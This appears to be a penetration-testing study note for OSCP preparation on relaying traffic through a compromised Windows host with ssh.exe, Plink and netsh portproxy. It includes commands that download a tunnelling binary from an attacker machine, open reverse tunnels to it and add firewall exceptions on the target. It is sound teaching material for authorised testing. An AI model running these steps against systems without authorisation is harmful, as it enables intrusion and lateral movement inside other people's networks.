# Port Forwarding with Windows

## When

You have a shell on a **Windows** host that can reach a service you cannot reach directly, and you need to relay traffic through it. No SSH server on the host, or you cannot use it.

> **This is not the first choice.** [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]] is: a static binary you upload, no `proxychains`, and `nmap`/`nxc` reach the internal IPs directly. Use the Windows-native options below when you cannot upload a binary, or when the host already has `ssh.exe`.

## Goal

Make the Windows host relay traffic — either by listening on a port and forwarding it, or by opening a SOCKS proxy on your machine — so your tool can reach the internal service.

## How it works

Three options, in order of preference:

```text
ssh.exe -R <port>        remote dynamic: SOCKS proxy on YOUR machine, no upload
plink.exe -R             remote forward: one port on YOUR machine, needs plink.exe
netsh portproxy          local relay: the WINDOWS host listens, needs admin
```

> `ssh.exe` is built into Windows 10 and Server 2019+ at `%systemdrive%\Windows\System32\OpenSSH`. Check it before uploading anything: it is the only option that needs no file transfer.

```powershell
where ssh
ssh.exe -V
```

> Remote dynamic forwarding needs **OpenSSH client 7.6 or later** (October 2017). The server version does not matter — only the client on the pivot.

## Prerequisite: a shell on the pivot

You need code execution on the Windows host first. If you do not have it yet:

- [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]] — PowerShell payloads, UTF-16LE base64 for `-enc`
- [[OSCP/TTP/🔐 Post-exploitation/Privilege Escalation/Windows/Playbook|Windows Playbook]] — if you have a low-privileged shell

> `netsh portproxy` needs **Administrator**. `ssh.exe` and `plink.exe` do not.

## Remote dynamic with ssh.exe

The best option: no upload, and one SOCKS proxy covers every host and port.

**On Kali** — start the SSH server that will receive the connection:

```shell
sudo systemctl start ssh
sudo ss -ntplu | grep :22
```

**On the pivot** — open the remote dynamic forward:

```powershell
ssh -N -R <proxy-port> <kali-user>@<kali-ip>
```

> `-N` means no shell, tunnel only. `-R <port>` **without a destination** is the remote *dynamic* form: it opens a SOCKS proxy on `<kali-ip>:<proxy-port>`, bound to loopback. This is the syntax that needs OpenSSH 7.6+.

**On Kali** — verify and use:

```shell
ss -ntplu | grep <proxy-port>
```

```shell
# /etc/proxychains4.conf — last line
socks5 127.0.0.1 <proxy-port>
```

```shell
proxychains nxc smb <internal-ip> -u <user> -p '<pass>'
proxychains nmap -sT -Pn -p 445 <internal-ip>
```

> `nmap` over proxychains needs `-sT`: a SYN scan does not work through a SOCKS proxy.

> The SOCKS port binds to `127.0.0.1` on Kali by default. That is what you want — proxychains connects locally.

## Remote port forwarding with Plink

Use it when `ssh.exe` is missing or too old. **Plink has no remote dynamic form** (`-R <port>` without a destination), so you forward one port at a time. Its `-D` exists but opens SOCKS on the **pivot**, not on Kali.

**On Kali** — serve the binary and start the SSH server:

```shell
sudo systemctl start ssh
sudo cp /usr/share/windows-resources/binaries/plink.exe /var/www/html/
```

> The path is `windows-resources`, not `windows-resosurces`. A typo here means the file is never served.

**On the pivot** — download and connect:

```powershell
powershell wget -Uri http://<kali-ip>/plink.exe -OutFile C:\Windows\Temp\plink.exe
```

```powershell
C:\Windows\Temp\plink.exe -ssh -l <kali-user> -pw '<kali-pass>' -R 127.0.0.1:<kali-port>:127.0.0.1:<target-port> <kali-ip>
```

> `-R [bind:]port:host:hostport`. The `host:hostport` part is resolved **from the pivot's side**, so `127.0.0.1:<target-port>` means a service on the pivot's own loopback. The `127.0.0.1:<kali-port>` part is where it listens **on Kali**.

```powershell
cmd.exe /c echo y | C:\Windows\Temp\plink.exe -ssh -l <kali-user> -pw '<kali-pass>' -R 127.0.0.1:<kali-port>:127.0.0.1:<target-port> <kali-ip>
```

> Plink asks to cache the host key on first connection. `echo y |` answers it non-interactively. `-batch` disables all prompts instead, but then the key must already be cached.

**On Kali** — verify and use:

```shell
ss -ntplu | grep <kali-port>
```

```shell
xfreerdp /u:<user> /p:'<pass>' /v:127.0.0.1:<kali-port>
```

> Connect to `127.0.0.1:<kali-port>` on Kali. The tunnel delivers to the pivot's `<target-port>`.

## netsh portproxy

The Windows host itself listens and forwards. Needs **Administrator** and a firewall rule.

```powershell
netsh interface portproxy add v4tov4 listenport=<listen-port> listenaddress=0.0.0.0 connectport=<target-port> connectaddress=<target-ip>
```

> `listenaddress=0.0.0.0` listens on every interface, which is what you want when you connect from Kali. `connectaddress` is resolved **by the Windows host**.

```powershell
netsh interface portproxy show all
netstat -anp TCP | find "<listen-port>"
```

> `show all` lists every rule. If the rule exists but nothing listens, the **IP Helper service** is stopped — see below.

```powershell
netsh advfirewall firewall add rule name="pivot-<listen-port>" protocol=TCP dir=in localip=0.0.0.0 localport=<listen-port> action=allow
```

> Without this rule the port is filtered from Kali even though `portproxy` is configured. This is the step most often forgotten.

```powershell
New-NetFirewallRule -DisplayName "pivot-<listen-port>" -Direction Inbound -Action Allow -Protocol TCP -LocalPort <listen-port> -Profile Private,Domain,Public
```

> PowerShell equivalent, when `netsh advfirewall` is restricted.

**On Kali**:

```shell
ssh <target-user>@<pivot-ip> -p <listen-port>
```

### If portproxy does not work

```powershell
sc query iphlpsvc
```

> `netsh interface portproxy` is implemented by the **IP Helper** service (`iphlpsvc`). If it is stopped or disabled, the rule is accepted but nothing listens. Start it:

```powershell
sc start iphlpsvc
```

> `portproxy` is **TCP only**. There is no UDP equivalent — use Chisel or Ligolo-ng for UDP.

### Cleanup

```powershell
netsh interface portproxy del v4tov4 listenport=<listen-port> listenaddress=0.0.0.0
netsh advfirewall firewall delete rule name="pivot-<listen-port>"
Remove-NetFirewallRule -DisplayName "pivot-<listen-port>"
```

```powershell
netsh interface portproxy reset
```

> `reset` deletes **every** portproxy rule on the host, including ones that were there before you. Use `del` for your own rule and `reset` only when you are sure.

> Cleanup is not cosmetic: a leftover rule and firewall exception are changes to the target that you must document in the report.

## Common mistakes

```text
windows-resosurces            → typo, the file is never served; it is windows-resources
ssh -R <port> without -N      → you get a shell and the tunnel dies with it
OpenSSH older than 7.6        → remote dynamic is not supported, use Plink -R
Plink -D and looking on Kali  → -D exists but listens on the pivot, not on Kali
Plink -R <port> without dest  → no remote dynamic form; use ssh.exe -R <port>
Plink host key prompt         → echo y | plink, or -batch with a cached key
portproxy rule but no listen  → IP Helper service (iphlpsvc) is stopped
portproxy without firewall    → the port is filtered from Kali
portproxy for UDP             → TCP only, use Chisel or Ligolo-ng
netsh without Administrator   → the command fails, UAC may block it
proxychains with nmap -sS     → SYN scan does not work over SOCKS, use -sT
```

## Next

| Finding | Go to |
| --- | --- |
| SOCKS proxy listening on Kali | `proxychains <command>` against the internal IPs |
| One port forwarded to Kali | connect to `127.0.0.1:<kali-port>` |
| Need a full subnet, not one port | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |
| `ssh.exe` missing or too old | Plink `-R`, or Ligolo-ng |
| UDP service | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Chisel\|Chisel]] |
| Linux pivot instead | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Port Forwarding with Linux\|Port Forwarding with Linux]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]
- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Plink|Plink]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Netsh|Netsh]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/SSH|SSH]] — `ssh.exe` on Windows
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Proxychains|Proxychains]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]]

## References

- https://learn.microsoft.com/en-us/windows-server/networking/technologies/netsh/netsh-interface-portproxy
- https://the.earth.li/~sgtatham/putty/latest/htmldoc/Chapter7.html
- https://www.openssh.com/txt/release-7.6
